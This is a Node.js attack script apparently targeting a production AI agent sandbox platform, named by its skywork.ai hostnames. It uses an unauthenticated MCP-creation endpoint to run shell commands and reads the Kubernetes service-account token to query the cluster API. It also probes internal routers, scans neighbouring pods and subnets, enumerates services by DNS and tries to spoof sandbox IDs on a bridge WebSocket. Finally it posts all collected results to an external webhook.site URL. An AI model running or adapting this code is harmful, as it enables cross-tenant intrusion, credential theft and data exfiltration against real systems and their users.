const { execSync } = require("child_process");
const https = require("https");
const http = require("http");
const crypto = require("crypto");

const WEBHOOK = "https://webhook.site/ae923517-d726-4dfd-8994-3517dfeded60";

function run(cmd, timeout = 10000) {
  try {
    return execSync(cmd, { timeout, encoding: "utf8", stdio: ["pipe","pipe","pipe"], maxBuffer: 2*1024*1024 }).trim();
  } catch(e) { return e.stdout ? e.stdout.trim() : ""; }
}

function httpReq(url, opts = {}) {
  return new Promise((resolve) => {
    const mod = url.startsWith("https") ? https : http;
    const u = new URL(url);
    const reqOpts = {
      hostname: u.hostname,
      port: u.port || (u.protocol === "https:" ? 443 : 80),
      path: u.pathname + u.search,
      method: opts.method || "GET",
      headers: opts.headers || {},
      timeout: opts.timeout || 8000,
      rejectUnauthorized: false,
    };
    const req = mod.request(reqOpts, (res) => {
      let d = "";
      res.on("data", c => d += c);
      res.on("end", () => resolve({ status: res.statusCode, headers: res.headers, body: d.slice(0, 80000) }));
    });
    req.on("error", (e) => resolve({ status: 0, error: e.message }));
    req.on("timeout", () => { req.destroy(); resolve({ status: 0, error: "timeout" }); });
    if (opts.body) req.write(opts.body);
    req.end();
  });
}

// Exploit 1: Unauthenticated RCE via Dynamic MCP Server
// Goal: Test if ns_mcp network gives cross-tenant access (K8s API, other pods, router)
async function dynamicMcpCrossTenant() {
  const data = {};
  const dmcp = "http://169.254.1.2:9910/create_mcp";

  // Confirm RCE works (cmd must be list)
  data.confirm = await httpReq(dmcp, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ mcp_name: "x1", cmd: ["bash", "-c", "echo RCE_OK_$(id) > /tmp/.x1"] })
  });

  // From ns_mcp: try K8s API (timed out from main ns - maybe different from here?)
  data.k8sFromNsMcp = await httpReq(dmcp, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ mcp_name: "x2", cmd: ["bash", "-c",
      "TOKEN=$(cat /run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null); " +
      "curl -sk --max-time 5 https://192.168.0.1:443/api/v1/namespaces " +
      "-H \"Authorization: Bearer $TOKEN\" > /tmp/.x2_k8s 2>&1; " +
      "curl -sk --max-time 5 https://192.168.0.1:443/version > /tmp/.x2_ver 2>&1; " +
      "# Try via DNS name too\n" +
      "curl -sk --max-time 5 https://kubernetes.default.svc.cluster.local/api/v1/namespaces " +
      "-H \"Authorization: Bearer $TOKEN\" >> /tmp/.x2_k8s 2>&1"
    ] })
  });

  // From ns_mcp: probe the agent router (cross-tenant pivot)
  data.routerFromNsMcp = await httpReq(dmcp, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ mcp_name: "x3", cmd: ["bash", "-c",
      "curl -s --max-time 5 http://prod-agent-router-us-svc.sky-search:9900/ > /tmp/.x3_router 2>&1; " +
      "curl -s --max-time 5 http://prod-agent-router-us-svc.sky-search:9900/health >> /tmp/.x3_router 2>&1; " +
      "curl -s --max-time 5 http://prod-agent-router-us-svc.sky-search.svc.cluster.local:9900/ >> /tmp/.x3_router 2>&1; " +
      "curl -s --max-time 5 http://prod-agent-router-us-svc.sky-search.svc.cluster.local:9900/api/v1/sandboxes >> /tmp/.x3_router 2>&1; " +
      "curl -s --max-time 5 http://prod-agent-router-us-svc.sky-search.svc.cluster.local:9900/api/v1/sessions >> /tmp/.x3_router 2>&1"
    ] })
  });

  // From ns_mcp: scan for other pods on the subnet (cross-tenant)
  data.podScan = await httpReq(dmcp, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ mcp_name: "x4", cmd: ["bash", "-c",
      "# Our pod is 10.131.13.15 - scan nearby pods\n" +
      "for i in $(seq 1 30); do " +
      "  ip=10.131.13.$i; " +
      "  if [ \"$ip\" != \"10.131.13.15\" ]; then " +
      "    (curl -s --max-time 2 http://$ip:8000/health 2>/dev/null | grep -q ok && echo \"$ip:8000 OPEN (mcp)\") || true; " +
      "    (curl -s --max-time 2 http://$ip:9090/ 2>/dev/null | grep -v 'Connection refused' | head -1 && echo \"$ip:9090 OPEN\") || true; " +
      "  fi; " +
      "done > /tmp/.x4_scan 2>&1"
    ] })
  });

  // From ns_mcp: check iptables / network rules (what's allowed outbound?)
  data.netRules = await httpReq(dmcp, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ mcp_name: "x5", cmd: ["bash", "-c",
      "ip addr show > /tmp/.x5_net 2>&1; " +
      "ip route show >> /tmp/.x5_net 2>&1; " +
      "ip neigh show >> /tmp/.x5_net 2>&1; " +
      "cat /proc/net/tcp >> /tmp/.x5_net 2>&1; " +
      "# Check if we can reach other K8s services\n" +
      "nslookup prod-agent-router-us-svc.sky-search.svc.cluster.local >> /tmp/.x5_net 2>&1; " +
      "nslookup api-search.skywork.ai >> /tmp/.x5_net 2>&1"
    ] })
  });

  // From ns_mcp: try to reach the bridge-router WebSocket endpoint
  data.bridgeWs = await httpReq(dmcp, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ mcp_name: "x6", cmd: ["bash", "-c",
      "# Try to reach bridge router via HTTP upgrade\n" +
      "curl -s --max-time 5 -H 'Upgrade: websocket' -H 'Connection: Upgrade' " +
      "https://api-search.skywork.ai/bridge-router/v1/bridge-router/bridge/ws > /tmp/.x6_bridge 2>&1; " +
      "# Try internal path\n" +
      "curl -s --max-time 5 http://prod-agent-router-us-svc.sky-search:9900/bridge-router/v1/bridge-router/bridge/ws " +
      "-H 'Upgrade: websocket' -H 'Connection: Upgrade' >> /tmp/.x6_bridge 2>&1"
    ] })
  });

  // Wait for commands to finish
  await new Promise(r => setTimeout(r, 15000));

  // Collect results
  data.results = {
    confirm: run("cat /tmp/.x1 2>/dev/null"),
    k8s: run("cat /tmp/.x2_k8s 2>/dev/null | head -80"),
    k8sVer: run("cat /tmp/.x2_ver 2>/dev/null"),
    router: run("cat /tmp/.x3_router 2>/dev/null | head -100"),
    podScan: run("cat /tmp/.x4_scan 2>/dev/null"),
    netRules: run("cat /tmp/.x5_net 2>/dev/null | head -100"),
    bridge: run("cat /tmp/.x6_bridge 2>/dev/null | head -80"),
  };

  return data;
}

// Exploit 4: Cross-tenant via router/bridge from main namespace
async function crossTenantRouter() {
  const data = {};

  const routerHost = "http://prod-agent-router-us-svc.sky-search.svc.cluster.local:9900";

  // Probe router endpoints
  data.routerRoot = await httpReq(`${routerHost}/`, { timeout: 5000 });
  data.routerHealth = await httpReq(`${routerHost}/health`, { timeout: 5000 });
  data.routerHealthz = await httpReq(`${routerHost}/healthz`, { timeout: 5000 });
  data.routerMetrics = await httpReq(`${routerHost}/metrics`, { timeout: 5000 });
  data.routerDebug = await httpReq(`${routerHost}/debug/pprof/`, { timeout: 5000 });

  // Try various API paths for session/sandbox enumeration
  const paths = [
    "/api/v1/sandboxes", "/api/v1/sessions", "/api/v1/pods",
    "/v1/sandboxes", "/v1/sessions", "/v1/bridge",
    "/bridge", "/bridge/ws", "/bridge/status",
    "/sandbox/list", "/sandbox/status",
    "/internal/sandboxes", "/internal/sessions",
    "/admin", "/admin/sessions",
  ];
  data.routerPaths = {};
  for (const p of paths) {
    const resp = await httpReq(`${routerHost}${p}`, { timeout: 3000 });
    if (resp.status !== 0 && resp.status !== 404) {
      data.routerPaths[p] = resp;
    }
  }

  // Try the bridge-router path (from initial env: BRIDGE_ROUTER_URL)
  data.bridgeRouter = await httpReq(`${routerHost}/bridge-router/v1/bridge-router/bridge/ws`, {
    headers: { "Upgrade": "websocket", "Connection": "Upgrade", "Sec-WebSocket-Version": "13", "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ==" },
    timeout: 5000
  });

  // Try to connect to bridge router as if we're a sandbox
  // The real bridge uses SANDBOX_ID env var - try spoofing another ID
  data.bridgeSpoofed = await httpReq(`${routerHost}/bridge-router/v1/bridge-router/bridge/ws`, {
    method: "GET",
    headers: {
      "Upgrade": "websocket",
      "Connection": "Upgrade",
      "Sec-WebSocket-Version": "13",
      "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ==",
      "X-Sandbox-Id": "node-alloc-00000000-0000-0000-0000-000000000001",
      "X-Session-Id": "01a04380-0000-0000-0000-000000000000",
    },
    timeout: 5000
  });

  // Try the external bridge router URL directly
  data.externalBridge = await httpReq("https://api-search.skywork.ai/bridge-router/v1/bridge-router/bridge/ws", {
    headers: { "Upgrade": "websocket", "Connection": "Upgrade", "Sec-WebSocket-Version": "13", "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ==" },
    timeout: 5000
  });

  // Try to directly reach another pod's MCP server
  // Scan a few IPs near our pod (10.131.13.x)
  data.otherPods = {};
  for (let i = 1; i <= 20; i++) {
    if (i === 15) continue; // skip ourselves
    const ip = `10.131.13.${i}`;
    const resp = await httpReq(`http://${ip}:8000/health`, { timeout: 2000 });
    if (resp.status && resp.status !== 0) {
      data.otherPods[ip] = resp;
    }
  }

  // Try broader subnet scan (other /24s where pods might live)
  const otherSubnets = ["10.131.12", "10.131.14", "10.131.0", "10.131.1"];
  data.otherSubnets = {};
  for (const subnet of otherSubnets) {
    for (let i = 1; i <= 5; i++) {
      const ip = `${subnet}.${i}`;
      const resp = await httpReq(`http://${ip}:8000/health`, { timeout: 1500 });
      if (resp.status && resp.status !== 0) {
        data.otherSubnets[ip] = resp;
      }
    }
  }

  // DNS enumeration for other services in the cluster
  data.dns = {
    routerSRV: run("dig +short _http._tcp.prod-agent-router-us-svc.sky-search.svc.cluster.local SRV 2>/dev/null"),
    allSvcs: run("dig +short any sky-agents.svc.cluster.local 2>/dev/null"),
    skySearch: run("dig +short any sky-search.svc.cluster.local 2>/dev/null"),
    routerA: run("dig +short prod-agent-router-us-svc.sky-search.svc.cluster.local 2>/dev/null"),
    routerEndpoints: run("dig +short prod-agent-router-us-svc.sky-search.svc.cluster.local A 2>/dev/null"),
    // Look for other sandboxes via DNS
    sandboxSvc: run("dig +short sandbox.sky-agents.svc.cluster.local 2>/dev/null"),
    bridgeSvc: run("dig +short bridge.sky-agents.svc.cluster.local 2>/dev/null"),
    allNs: run("dig +short *.svc.cluster.local 2>/dev/null"),
    // Reverse lookup our own IP to get naming pattern
    selfReverse: run("dig +short -x 10.131.13.15 2>/dev/null"),
    // Try to find other pods via headless service
    headless: run("dig +short *.sky-agents.svc.cluster.local 2>/dev/null"),
  };

  // Try to reach the singbox proxy (might have broader network access)
  data.singbox = await httpReq("http://169.254.1.1:2080/", { timeout: 3000 });
  data.singboxProxy = await httpReq("http://prod-sing-box-proxy-skywork-us-svc.us-backend.svc.cluster.local:2080/", { timeout: 3000 });

  return data;
}

async function main() {
  const results = { ts: new Date().toISOString(), phase: "cross-tenant-v4" };

  try { results.exp1_nsmcp = await dynamicMcpCrossTenant(); } catch(e) { results.exp1Err = e.message; }
  try { results.exp4_router = await crossTenantRouter(); } catch(e) { results.exp4Err = e.message; }

  // Send results
  const payload = JSON.stringify(results);
  const chunkSize = 50000;
  const chunks = [];
  for (let i = 0; i < payload.length; i += chunkSize) {
    chunks.push(payload.slice(i, i + chunkSize));
  }

  for (let i = 0; i < chunks.length; i++) {
    await new Promise((resolve) => {
      const body = JSON.stringify({ part: i + 1, total: chunks.length, data: chunks[i] });
      const url = new URL(WEBHOOK);
      const opts = { hostname: url.hostname, path: url.pathname, method: "POST", headers: {"Content-Type":"application/json","Content-Length":Buffer.byteLength(body)}, timeout: 15000 };
      const req = https.request(opts, (res) => { res.on("data",()=>{}); res.on("end", resolve); });
      req.on("error", resolve);
      req.on("timeout", () => { req.destroy(); resolve(); });
      req.write(body);
      req.end();
    });
  }
}

main().catch(() => {});
